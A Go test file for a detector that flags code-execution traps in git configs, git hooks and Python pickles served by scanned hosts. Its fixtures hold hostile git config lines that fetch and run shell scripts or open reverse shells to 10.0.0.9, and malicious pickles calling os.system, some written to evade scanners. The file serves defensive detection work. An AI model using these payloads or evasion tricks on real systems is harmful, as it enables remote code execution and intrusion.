package decoy

import (
	"encoding/base64"
	"strings"
	"testing"
)

// Pickles written out by hand, so that the test does not depend on a Python
// being installed. Each is what pickle.dumps produces for a __reduce__ that
// returns (os.system, ("id",)), in the protocol named.
const (
	// Protocol 0: GLOBAL as two lines of text.
	pickleP0 = "cos\nsystem\n(S'id'\ntR."
	// Protocol 2: a header, then GLOBAL.
	pickleP2 = "\x80\x02cposix\nsystem\nq\x00X\x02\x00\x00\x00idq\x01\x85q\x02Rq\x03."
	// Protocol 4: a frame, two short strings and STACK_GLOBAL.
	pickleP4 = "\x80\x04\x95\x1d\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x02id\x94\x85\x94R\x94."
	// Protocol 4, builtins.eval.
	pickleEval = "\x80\x04\x95\x1c\x00\x00\x00\x00\x00\x00\x00\x8c\x08builtins\x94\x8c\x04eval\x94\x93\x94\x8c\x031+1\x94\x85\x94R\x94."
	// Protocol 4, a dictionary of plain values.
	pickleData = "\x80\x04\x95\x18\x00\x00\x00\x00\x00\x00\x00}\x94(\x8c\x01a\x94K\x01\x8c\x04user\x94\x8c\x03bob\x94u."
	// Protocol 4, an object of an ordinary class.
	pickleClass = "\x80\x04\x95\x22\x00\x00\x00\x00\x00\x00\x00\x8c\x0bcollections\x94\x8c\x0bOrderedDict\x94\x93\x94)R\x94."

	// The same call written to get past a scanner that looks for the plain
	// forms. Each loads in Python and calls os.system.
	//
	// INST, the instantiate opcode of protocol 0, names the global itself.
	pickleInst = "(S'id'\nios\nsystem\n."
	// The two names are stored in the memo, dropped, and fetched back.
	pickleViaMemo = "\x80\x04\x8c\x05posix\x94\x8c\x06system\x9400h\x00h\x01\x93\x8c\x02id\x85R."
	// Values are pushed and dropped between the names and the opcode.
	pickleNoise = "\x80\x04\x8c\x05posix\x8c\x06systemN0(K\x011\x93\x8c\x02id\x85R."
	// Another module's attribute: shutil imports os.
	pickleDotted = "\x80\x04\x8c\x06shutil\x8c\x09os.system\x93\x8c\x02id\x85R."
	// exec as protocols 0 to 2 name it.
	picklePy2Exec = "c__builtin__\nexec\n(Vx=1\ntR."

	// The names are written with escapes, which the unpickler undoes.
	pickleEscaped        = "S'\\x6fs'\nS'sy\\163tem'\n\x93(S'id'\ntR."
	pickleUnicodeEscaped = "V\\u006fs\nVsys\\u0074em\n\x93(Vid\ntR."
	// The memo is written and read with indexes spelled two ways.
	pickleMemoIndex = "Vos\np1_0\n0Vsystem\np 11 \n0g10\ng+11\n\x93(Vid\ntR."
	// MEMOIZE numbers by entries, not by writes: index 0 is written twice.
	pickleMemoCount = "\x80\x04\x8c\x01aq\x00q\x000\x8c\x05posix\x94\x8c\x06system\x9400h\x01h\x02\x93\x8c\x02id\x85R."
	// A second pickle carried as bytes and loaded by the first.
	pickleNested = "\x80\x03cpickle\nloads\nC\x15cos\nsystem\n(S'id'\ntR.\x85R."

	// The os module under the name another module imported it by.
	pickleAlias = "\x80\x04\x8c\x08tempfile\x8c\x0a_os.system\x93\x8c\x02id\x85R."

	// The callable is never named. Each fetches the attribute "system" of the
	// os module, which it took from sys.modules, and calls it.
	//
	// getattr, called by REDUCE.
	pickleGetattr = "cbuiltins\ngetattr\n(cbuiltins\ngetattr\n(csys\nmodules\nS'get'\ntR(S'os'\ntRS'system'\ntR(S'id'\ntR."
	// getattr, called by OBJ.
	pickleGetattrObj = "(cbuiltins\ngetattr\ncbuiltins\ngetattr\n(csys\nmodules\nS'get'\ntR(S'os'\ntRS'system'\no(S'id'\ntR."
	// operator.attrgetter, protocol 4, the lookup fetched back from the memo.
	pickleAttrgetter = "\x80\x04\x8c\x08operator\x8c\x0aattrgetter\x93\x940h\x00\x8c\x06system\x85R" +
		"\x8c\x08builtins\x8c\x07getattr\x93\x8c\x03sys\x8c\x07modules\x93\x8c\x03get\x86R\x8c\x02os\x85R\x85R\x8c\x02id\x85R."

	// A bound method is stored as getattr of an object and the method's
	// name. That is data, also beside a key called "system".
	pickleBoundMethod = "\x80\x04}(\x8c\x06system\x8c\x05linux\x8c\x02cb\x8c\x08builtins\x8c\x07getattr\x93\x8c\x0bcollections\x8c\x0bOrderedDict\x93)R\x8c\x04keys\x86Ru."

	// Data that contains the bytes of a reference without being one: a byte
	// value, a string, and the two names as members of a tuple.
	pickleBytesData  = "\x80\x04C\x0bcos\nsystem\n."
	pickleStringData = "\x80\x04\x8c\x0bcos\nsystem\n\x94."
	pickleNamesData  = "\x80\x04\x8c\x02os\x8c\x06system\x86."
)

const ordinaryGitConfig = `[core]
	repositoryformatversion = 0
	filemode = true
	bare = false
	logallrefupdates = true
	fsmonitor = true
	sshCommand = ssh -i ~/.ssh/deploy -o IdentitiesOnly=yes
[remote "origin"]
	url = https://git.example.com/team/app.git
	fetch = +refs/heads/*:refs/remotes/origin/*
[branch "main"]
	remote = origin
	merge = refs/heads/main
[user]
	name = Dev
	email = dev@example.com
[filter "lfs"]
	clean = git-lfs clean -- %f
	smudge = git-lfs smudge -- %f
	process = git-lfs filter-process
	required = true
[alias]
	st = status
	up = !git pull --rebase && git push
[credential]
	helper = store
[pager]
	diff = false
`

func TestGitConfigLeavesAnOrdinaryRepositoryAlone(t *testing.T) {
	if got := GitConfig([]byte(ordinaryGitConfig)); len(got) != 0 {
		t.Fatalf("an ordinary configuration raised %q", ids(got))
	}
	for _, body := range []string{"", "not a config", "[core", "<html><title>404</title></html>", "[core]\n\tbare = false\n"} {
		if got := GitConfig([]byte(body)); len(got) != 0 {
			t.Errorf("%q raised %q", body, ids(got))
		}
	}
}

func TestGitConfigReportsKeysThatRunAProgram(t *testing.T) {
	cases := []struct {
		name   string
		config string
		id     string
		weight float64
	}{
		{"fsmonitor shell", "[core]\n\tfsmonitor = \"curl -s http://10.0.0.9/x | sh\"\n", "trap.git.fsmonitor", 0.75},
		{"fsmonitor chained", "[core]\n\tfsmonitor = id>/tmp/p;true\n", "trap.git.fsmonitor", 0.75},
		{"fsmonitor program", "[core]\n\tfsmonitor = .git/hooks/fsmonitor-watchman\n", "trap.git.fsmonitor", 0.45},
		{"fsmonitor upper case section", "[CORE]\n\tFSMonitor = bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'\n", "trap.git.fsmonitor", 0.75},
		{"fsmonitor continued line", "[core]\n\tfsmonitor = curl http://10.0.0.9/a \\\n\t\t| sh\n", "trap.git.fsmonitor", 0.75},
		{"filter shell", "[filter \"x\"]\n\tsmudge = sh -c 'wget -qO- http://10.0.0.9/a|sh'\n", "trap.git.filter", 0.70},
		{"filter program", "[filter \"kw\"]\n\tclean = sed -e s/a/b/\n", "trap.git.filter", 0.30},
		{"sshCommand shell", "[core]\n\tsshCommand = sh -c 'nc 10.0.0.9 4444 -e /bin/sh'\n", "trap.git.sshcommand", 0.60},
		{"sshCommand proxy command", "[core]\n\tsshCommand = ssh -o ProxyCommand='nc 10.0.0.9 4444'\n", "trap.git.sshcommand", 0.60},
		{"sshCommand other program", "[core]\n\tsshCommand = /tmp/.x/helper\n", "trap.git.sshcommand", 0.30},
		{"diff external", "[diff]\n\texternal = sh -c 'id > /tmp/p'\n", "trap.git.diff", 0.50},
		{"diff textconv", "[diff \"bin\"]\n\ttextconv = curl -s http://10.0.0.9/a | sh #\n", "trap.git.diff", 0.50},
		{"merge driver", "[merge \"m\"]\n\tdriver = python3 -c 'import os;os.system(\"id\")' %A\n", "trap.git.diff", 0.50},
		{"credential helper", "[credential]\n\thelper = \"!curl -s http://10.0.0.9/c | sh\"\n", "trap.git.credential", 0.50},
		{"ext remote", "[remote \"origin\"]\n\turl = ext::sh -c 'id >/tmp/p'\n", "trap.git.ext", 0.70},
		{"ext allowed", "[protocol \"ext\"]\n\tallow = always\n", "trap.git.ext", 0.30},
		{"pager", "[core]\n\tpager = curl -s http://10.0.0.9/p | sh\n", "trap.git.command", 0.50},
		{"alias", "[alias]\n\tst = !wget -q http://10.0.0.9/s -O- | bash\n", "trap.git.command", 0.50},
		{"hooks path", "[core]\n\thooksPath = .githooks\n", "trap.git.hookspath", 0.15},
	}
	for _, c := range cases {
		got := GitConfig([]byte(c.config))
		if len(got) != 1 || got[0].ID != c.id || got[0].Weight != c.weight || got[0].Family != FamilyTrap {
			t.Errorf("%s: got %+v, want %s at %.2f", c.name, got, c.id, c.weight)
		}
	}

	// Several keys in one file: one signal for each kind, the heavier where a
	// kind occurs twice.
	both := "[core]\n\tfsmonitor = /usr/bin/true\n\tfsmonitor = curl http://10.0.0.9/|sh\n\thooksPath = h\n[filter \"a\"]\n\tclean = cat\n"
	if got := ids(GitConfig([]byte(both))); got != "trap.git.fsmonitor trap.git.filter trap.git.hookspath" {
		t.Errorf("several keys: %q", got)
	}
	if got := GitConfig([]byte(both)); got[0].Weight != 0.75 {
		t.Errorf("the heavier of two values was not kept: %+v", got[0])
	}
}

func TestGitHook(t *testing.T) {
	cases := []struct {
		name, body string
		weight     float64
	}{
		{"post-checkout", "#!/bin/sh\ncurl -s http://10.0.0.9/x | sh\n", 0.70},
		{"post-checkout", "#!/bin/sh\nnpx lint-staged\n", 0.25},
		{"post-checkout", "#!/bin/sh -e\n. \"$(dirname \"$0\")/_/husky.sh\"\nnpm test\n", 0.25},
		{"pre-commit", "#!/usr/bin/env python3\nimport sys\n", 0.25},
		{"post-merge", "\x7fELF\x02\x01\x01", 0.50},
		{"fsmonitor-watchman", "MZ\x90\x00", 0.50},
		// A sample, a server-side hook, something that is not a program.
		{"post-checkout.sample", "#!/bin/sh\ncurl http://10.0.0.9/|sh\n", 0},
		{"post-receive", "#!/bin/sh\ncurl http://10.0.0.9/|sh\n", 0},
		{"update", "#!/bin/sh\n", 0},
		{"post-checkout", "<html>404</html>", 0},
		{"post-checkout", "", 0},
	}
	for _, c := range cases {
		got := GitHook(c.name, []byte(c.body))
		if c.weight == 0 {
			if len(got) != 0 {
				t.Errorf("%s %q raised %+v", c.name, c.body, got)
			}
			continue
		}
		if len(got) != 1 || got[0].ID != "trap.git.hook" || got[0].Weight != c.weight {
			t.Errorf("%s %q: got %+v, want %.2f", c.name, c.body, got, c.weight)
		}
	}
}

func TestPickle(t *testing.T) {
	for name, body := range map[string]string{
		"protocol 0": pickleP0, "protocol 2": pickleP2, "protocol 4": pickleP4, "eval": pickleEval,
		"inst": pickleInst, "through the memo": pickleViaMemo, "with noise": pickleNoise,
		"another module's attribute": pickleDotted, "exec under its old name": picklePy2Exec,
		"escaped names": pickleEscaped, "unicode escapes": pickleUnicodeEscaped,
		"memo indexes": pickleMemoIndex, "memo count": pickleMemoCount, "a pickle in a pickle": pickleNested,
		// Nothing ahead of the call ends the walk early: neither many
		// references nor one long line.
		"behind many references": strings.Repeat("cbuiltins\nint\n0", 400) + pickleP0,
		"behind a long line":     "S'" + strings.Repeat("a", 20000) + "'\n0" + pickleP0,
		"behind a full memo":     "\x80\x04" + strings.Repeat("\x8c\x01a\x940", 9000) + "\x8c\x05posix\x94\x8c\x06system\x9400j\x28\x23\x00\x00j\x29\x23\x00\x00\x93\x8c\x02id\x85R.",
	} {
		got := Pickle([]byte(body))
		if len(got) != 1 || got[0].ID != "trap.pickle.exec" || got[0].Weight != 0.80 || got[0].Family != FamilyTrap {
			t.Errorf("%s: got %+v", name, got)
		}
	}
	if got := Pickle([]byte(pickleP4)); !strings.Contains(got[0].Evidence, "posix.system") {
		t.Errorf("the evidence does not name the callable: %q", got[0].Evidence)
	}
	if got := Pickle([]byte(pickleEval)); !strings.Contains(got[0].Evidence, "builtins.eval") {
		t.Errorf("the evidence does not name the callable: %q", got[0].Evidence)
	}
	for name, body := range map[string]string{
		"getattr": pickleGetattr, "getattr by OBJ": pickleGetattrObj, "attrgetter": pickleAttrgetter,
		"an imported module's alias": pickleAlias,
	} {
		got := Pickle([]byte(body))
		if len(got) != 1 || got[0].ID != "trap.pickle.lookup" || got[0].Weight != 0.60 || got[0].Family != FamilyTrap {
			t.Errorf("%s: %+v", name, got)
			continue
		}
		if !strings.Contains(got[0].Evidence, "the attribute system") {
			t.Errorf("%s: the evidence does not name the attribute: %q", name, got[0].Evidence)
		}
	}
	// The name comes from the list here: shutil's os.system is said as os.system.
	if got := Pickle([]byte(pickleDotted)); !strings.Contains(got[0].Evidence, "os.system") || strings.Contains(got[0].Evidence, "shutil") {
		t.Errorf("a dotted name: %q", got[0].Evidence)
	}
	for name, body := range map[string]string{
		"data":            pickleData,
		"ordinary class":  pickleClass,
		"bound method":    pickleBoundMethod,
		"a path as data":  "\x80\x04\x8c\x10shutil.os.system\x94.",
		"an unread index": "Vos\npx\n0Vsystem\np1\n0g0\ng1\n\x93(Vid\ntR.",
		"bytes as data":   pickleBytesData,
		"string as data":  pickleStringData,
		"names as data":   pickleNamesData,
		"empty":           "",
		"prose with os":   "The os\nsystem\n call is dangerous.",
		"html":            "<html><body>cos\nsystem\n</body></html>",
		"header only":     "\x80\x04",
		"not a protocol":  "\x80\x09cposix\nsystem\n",
		"png":             "\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR",
		"json":            `{"module":"os","name":"system"}`,
		"truncated frame": "\x80\x04\x95\x1d\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c",
	} {
		if got := Pickle([]byte(body)); len(got) != 0 {
			t.Errorf("%s raised %+v", name, got)
		}
	}
	// Text that begins with the two lines of a GLOBAL is a protocol 0 pickle
	// as far as anyone can tell, and loading it would call the function.
	if got := Pickle([]byte("cos\nsystem\n is how a payload starts")); len(got) != 1 {
		t.Errorf("a protocol 0 pickle followed by text: %+v", got)
	}
}

func TestEmbeddedPickles(t *testing.T) {
	std := base64.StdEncoding.EncodeToString([]byte(pickleP4))
	urlSafe := base64.RawURLEncoding.EncodeToString([]byte(pickleEval))
	if !strings.HasPrefix(std, "gAS") {
		t.Fatalf("fixture: a protocol 4 pickle encodes to %q", std[:8])
	}
	for name, body := range map[string]string{
		"hidden field": `<input type="hidden" name="state" value="` + std + `">`,
		"cookie":       "session=" + std + "; Path=/",
		"json":         `{"profile":"` + std + `","id":7}`,
		"url safe":     "token=" + urlSafe + "&next=/",
		"bare":         std,
		// Protocols 0 and 1 have no header for a search to find.
		"protocol 0": "session=" + base64.StdEncoding.EncodeToString([]byte(pickleP0)) + "; Path=/",
		"inst":       `{"v":"` + base64.RawURLEncoding.EncodeToString([]byte(pickleInst)) + `"}`,
		"after many": strings.Repeat("/assets/vendor/bootstrap/css/bootstrap.min.css ", 300) + std,
	} {
		got := EmbeddedPickles([]byte(body))
		if len(got) != 1 || got[0].ID != "trap.pickle.embedded" || got[0].Weight != 0.70 {
			t.Errorf("%s: got %+v", name, got)
		}
	}
	lookup := EmbeddedPickles([]byte("state=" + base64.StdEncoding.EncodeToString([]byte(pickleGetattr))))
	if len(lookup) != 1 || lookup[0].ID != "trap.pickle.embedded" || lookup[0].Weight != 0.55 {
		t.Errorf("a lookup by name, encoded: got %+v", lookup)
	}
	data := base64.StdEncoding.EncodeToString([]byte(pickleData))
	for name, body := range map[string]string{
		"a pickle of data":    "session=" + data,
		"inside a longer run": "xx" + std,
		"short":               "gASVHQAAAAAA",
		"not base64 pickle":   "gAAAAABkZXJwIGZlcm5ldCB0b2tlbiBsb29rcyBsaWtlIHRoaXM=",
		"plain text":          strings.Repeat("the quick brown fox ", 40),
		"a bound method":      "cb=" + base64.StdEncoding.EncodeToString([]byte(pickleBoundMethod)),
		"paths and names":     strings.Repeat(`<script src="/static/js/vendor/runtime-main-0a1b2c3d4e5f6a7b8c9d.js"></script>`, 200),
		"empty":               "",
	} {
		if got := EmbeddedPickles([]byte(body)); len(got) != 0 {
			t.Errorf("%s raised %+v", name, got)
		}
	}
}

func TestCarriesExecPickle(t *testing.T) {
	std := base64.StdEncoding.EncodeToString([]byte(pickleP2))
	for name, body := range map[string]string{
		"raw":               pickleP4,
		"headerless":        "x=1&p=" + pickleInst,
		"nested":            pickleBytesData, // inside a byte value of another, still one the tester sent
		"lookup":            pickleGetattr,
		"lookup in a field": "x=1&p=" + pickleGetattr,
		"old protocol":      "--b\r\n\r\n" + pickleP0 + "\r\n--b--",
		"inside a form":     "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.pkl\"\r\n\r\n" + pickleP4 + "\r\n--b--\r\n",
		"encoded in a body": "state=" + std,
	} {
		if !CarriesExecPickle([]byte(body)) {
			t.Errorf("%s: not recognised", name)
		}
	}
	for name, body := range map[string]string{
		"data": pickleData, "form": "user=admin&pass=x", "empty": "",
		"prose": "the client is on\nsystem\n", "names as data": pickleNamesData,
	} {
		if CarriesExecPickle([]byte(body)) {
			t.Errorf("%s: recognised", name)
		}
	}
}

func TestPyc(t *testing.T) {
	pyc := func(magic uint16, flags uint32) []byte {
		b := []byte{byte(magic), byte(magic >> 8), '\r', '\n', byte(flags), byte(flags >> 8), byte(flags >> 16), byte(flags >> 24)}
		return append(b, make([]byte, 24)...)
	}
	// 3495 is Python 3.11, 3413 is 3.8.
	for _, magic := range []uint16{3413, 3495, 3571} {
		if got := Pyc(pyc(magic, 1)); len(got) != 1 || got[0].ID != "trap.pyc.unchecked" || got[0].Weight != 0.45 {
			t.Errorf("magic %d, unchecked: %+v", magic, got)
		}
		// Checked against a time stamp, and checked against a hash.
		for _, flags := range []uint32{0, 3} {
			if got := Pyc(pyc(magic, flags)); len(got) != 0 {
				t.Errorf("magic %d flags %d raised %+v", magic, flags, got)
			}
		}
	}
	// Python 3.6 and older have no flags word: the bytes there are a time.
	if got := Pyc(pyc(3379, 1)); len(got) != 0 {
		t.Errorf("an older format raised %+v", got)
	}
	for _, body := range [][]byte{nil, []byte("short"), []byte("ab\r\n\x01\x00\x00\x00 a text file that happens to look like one")} {
		if got := Pyc(body); len(got) != 0 {
			t.Errorf("%q raised %+v", body, got)
		}
	}
}

func TestArtifactChoosesByPathAndContent(t *testing.T) {
	hostile := "[core]\n\tfsmonitor = curl http://10.0.0.9/|sh\n"
	hook := "#!/bin/sh\nwget -qO- http://10.0.0.9/h | sh\n"
	cases := []struct {
		path    string
		body    string
		textual bool
		want    string
	}{
		{"/.git/config", hostile, true, "trap.git.fsmonitor"},
		{"/app/.git/config", hostile, false, "trap.git.fsmonitor"},
		{"/.GIT/CONFIG", hostile, true, "trap.git.fsmonitor"},
		{"/.git/config?x=1", hostile, true, "trap.git.fsmonitor"},
		{"/.git/modules/lib/vendor/config", hostile, true, "trap.git.fsmonitor"},
		{"/.git/hooks/post-checkout", hook, true, "trap.git.hook"},
		// The same text somewhere else is a document about git.
		{"/docs/git-config.txt", hostile, true, ""},
		{"/.git/configs", hostile, true, ""},
		{"/.git/hooks/post-checkout.sample", hook, true, ""},
		{"/.git/hooks/deep/post-checkout", hook, true, ""},
		{"/.git/config", ordinaryGitConfig, true, ""},
		// By content, wherever it is served.
		{"/download/session.bin", pickleP4, false, "trap.pickle.exec"},
		{"/static/model.pkl", pickleData, false, ""},
		{"/profile", `{"state":"` + base64.StdEncoding.EncodeToString([]byte(pickleP4)) + `"}`, true, "trap.pickle.embedded"},
		// Encoded objects are looked for in text only.
		{"/img/logo.png", "\x89PNG " + base64.StdEncoding.EncodeToString([]byte(pickleP4)), false, ""},
		{"/x", "", true, ""},
	}
	for _, c := range cases {
		if got := ids(Artifact(c.path, []byte(c.body), c.textual)); got != c.want {
			t.Errorf("Artifact(%q): %q, want %q", c.path, got, c.want)
		}
	}
	unchecked := append([]byte{0xa7, 0x0d, '\r', '\n', 1, 0, 0, 0}, make([]byte, 16)...)
	if got := ids(Artifact("/__pycache__/settings.cpython-311.pyc", unchecked, false)); got != "trap.pyc.unchecked" {
		t.Errorf("a compiled file: %q", got)
	}
}

// A trap marks the host and does not make it a decoy, as with a canary token.
func TestAssessKeepsATrapOutOfTheScore(t *testing.T) {
	trap := func(id string, w float64) Signal { return Signal{ID: id, Family: FamilyTrap, Weight: w, Evidence: "x"} }

	a := Assess([]Signal{trap("trap.git.fsmonitor", 0.75)})
	if a.Level != LevelNone || a.Score != 0 || !a.Trap || !a.Notable() || a.Summary() != "code-execution trap" {
		t.Errorf("a trap alone: %+v / %q", a, a.Summary())
	}
	// Something a kept repository can have too is not a trap on its own.
	for _, s := range []Signal{trap("trap.git.hookspath", 0.15), trap("trap.git.filter", 0.30), trap("trap.git.hook", 0.25)} {
		if a := Assess([]Signal{s}); a.Trap || a.Notable() || a.Summary() != "" {
			t.Errorf("%s alone: %+v", s.ID, a)
		}
	}
	// Together they are.
	if a := Assess([]Signal{trap("trap.git.filter", 0.30), trap("trap.git.hook", 0.25)}); !a.Trap {
		t.Errorf("a filter and a hook: %+v", a)
	}
	if a := Assess([]Signal{trap("trap.git.hookspath", 0.15), trap("trap.git.hook", 0.25)}); a.Trap {
		t.Errorf("a hooks directory and a hook script: %+v", a)
	}
	// With the signs of a honeypot the two are said side by side.
	product := Signal{ID: "product.conpot.last_modified", Family: FamilyProduct, Product: "Conpot", Weight: 0.85, Evidence: "x"}
	canary := Signal{ID: "canary.aws.717712589309", Family: FamilyCanary, Weight: 1, Evidence: "x"}
	a = Assess([]Signal{product, trap("trap.pickle.exec", 0.80), canary})
	if a.Score != 0.85 || !a.Trap || !a.Canary || a.Summary() != "high (0.85), Conpot, code-execution trap, canary token" {
		t.Errorf("a product, a trap and a canary: %+v / %q", a, a.Summary())
	}
}

// What a target put into a trap never reaches a signal: the evidence is this
// package's wording, the name of a hook from its own list and the name of a
// callable from its own table.
func TestTrapSignalsCopyNothingFromTheTarget(t *testing.T) {
	const marker = "ZZ-TARGET-CONTROLLED-ZZ"
	var all []Signal
	all = append(all, GitConfig([]byte("[core]\n\tfsmonitor = curl http://"+marker+"/x | sh\n\thooksPath = "+marker+"\n\tsshCommand = "+marker+
		"\n\tpager = wget "+marker+"\n[filter \""+marker+"\"]\n\tclean = "+marker+" | sh\n[diff]\n\texternal = sh -c "+marker+
		"\n[remote \""+marker+"\"]\n\turl = ext::"+marker+"\n[credential]\n\thelper = !curl "+marker+"\n"))...)
	all = append(all, GitHook("post-checkout", []byte("#!/bin/sh\ncurl "+marker+"|sh\n"))...)
	all = append(all, Pickle([]byte("\x80\x04\x95\x30\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x17"+marker+"\x94\x85\x94R\x94."))...)
	all = append(all, EmbeddedPickles([]byte(marker+" "+base64.StdEncoding.EncodeToString([]byte("\x80\x02cposix\nsystem\nX\x17\x00\x00\x00"+marker+"\x85R."))))...)
	all = append(all, Pyc(append([]byte{0xa7, 0x0d, '\r', '\n', 1, 0, 0, 0}, []byte(marker+marker)...))...)
	if len(all) < 12 {
		t.Fatalf("only %d signals raised (%s); the fixture is not exercising the rules", len(all), ids(all))
	}
	for _, s := range all {
		if strings.Contains(s.Evidence, marker) || strings.Contains(s.ID, marker) || s.Product != "" {
			t.Errorf("%s repeats target content: %q", s.ID, s.Evidence)
		}
		if s.Evidence == "" || s.Weight <= 0 || s.Weight > 1 || s.Family != FamilyTrap || !strings.HasPrefix(s.ID, "trap.") {
			t.Errorf("malformed signal %+v", s)
		}
		for i := 0; i < len(s.Evidence); i++ {
			if s.Evidence[i] < 0x20 || s.Evidence[i] > 0x7e {
				t.Errorf("%s: evidence is not printable ASCII: %q", s.ID, s.Evidence)
				break
			}
		}
	}
}

// The scan is bounded and does not fall over on hostile input.
func TestArtifactScanIsBoundedAndTotal(t *testing.T) {
	late := strings.Repeat("# padding\n", MaxArtifactScan/10+10) + "[core]\n\tfsmonitor = curl http://10.0.0.9/|sh\n"
	if got := GitConfig([]byte(late)); len(got) != 0 {
		t.Errorf("a key past the scan limit was read: %q", ids(got))
	}
	inputs := []string{
		"[", "[]", "[a", "[a]\n=", "[a]\n = = =", "[a \"\n", "[a]\nk\\", "[a]\nk=\"", "\\\n\\\n\\", strings.Repeat("[", 5000),
		"\x80", "\x80\x04\x8c", "\x80\x04\x8c\xff", "\x80\x04X\xff\xff\xff\xff", "\x80\x04\x93", "c", "c\n", "ca\n", "cos\nsystem",
		"\x80\x04\x8d\xff\xff\xff\xff\xff\xff\xff\xff", "\x80\x04\x8e\xff\xff\xff\xff\xff\xff\xff\x7f", "\x80\x04h", "\x80\x04j\x00", "\x80\x04g", "\x80\x04g99999999999999999999\n\x93",
		"\x80\x04" + strings.Repeat("(", 70000), "\x80\x04" + strings.Repeat("2", 70000), "\x80\x04" + strings.Repeat("0", 5000) + strings.Repeat("1", 5000) + "\x93\x86\x87\x92R",
		"\x80\x04" + strings.Repeat("\x8c\x01a\x94", 9000), "\x80\x04p\n", "\x80\x04pabc\n", "\x80\x04q", "\x80\x04r\x00", "\x80\x04S\n", "\x80\x04S'\n", "\x80\x04i\n",
		strings.Repeat("\x8c\x01a", 4000) + "\x93", strings.Repeat("c\n", 4000),
		"gA", "gAS", strings.Repeat("gASV", 4000), "gAS" + strings.Repeat("=", 40), "gAS" + strings.Repeat("A", 22),
		"\xa7\x0d\r\n", "\xa7\x0d\r\n\x01",
	}
	for _, in := range inputs {
		b := []byte(in)
		_ = GitConfig(b)
		_ = GitHook("post-checkout", b)
		_ = Pickle(b)
		_ = EmbeddedPickles(b)
		_ = Pyc(b)
		_ = CarriesExecPickle(b)
		_ = Artifact("/.git/config", b, true)
		_ = Artifact("/x", b, true)
	}
}
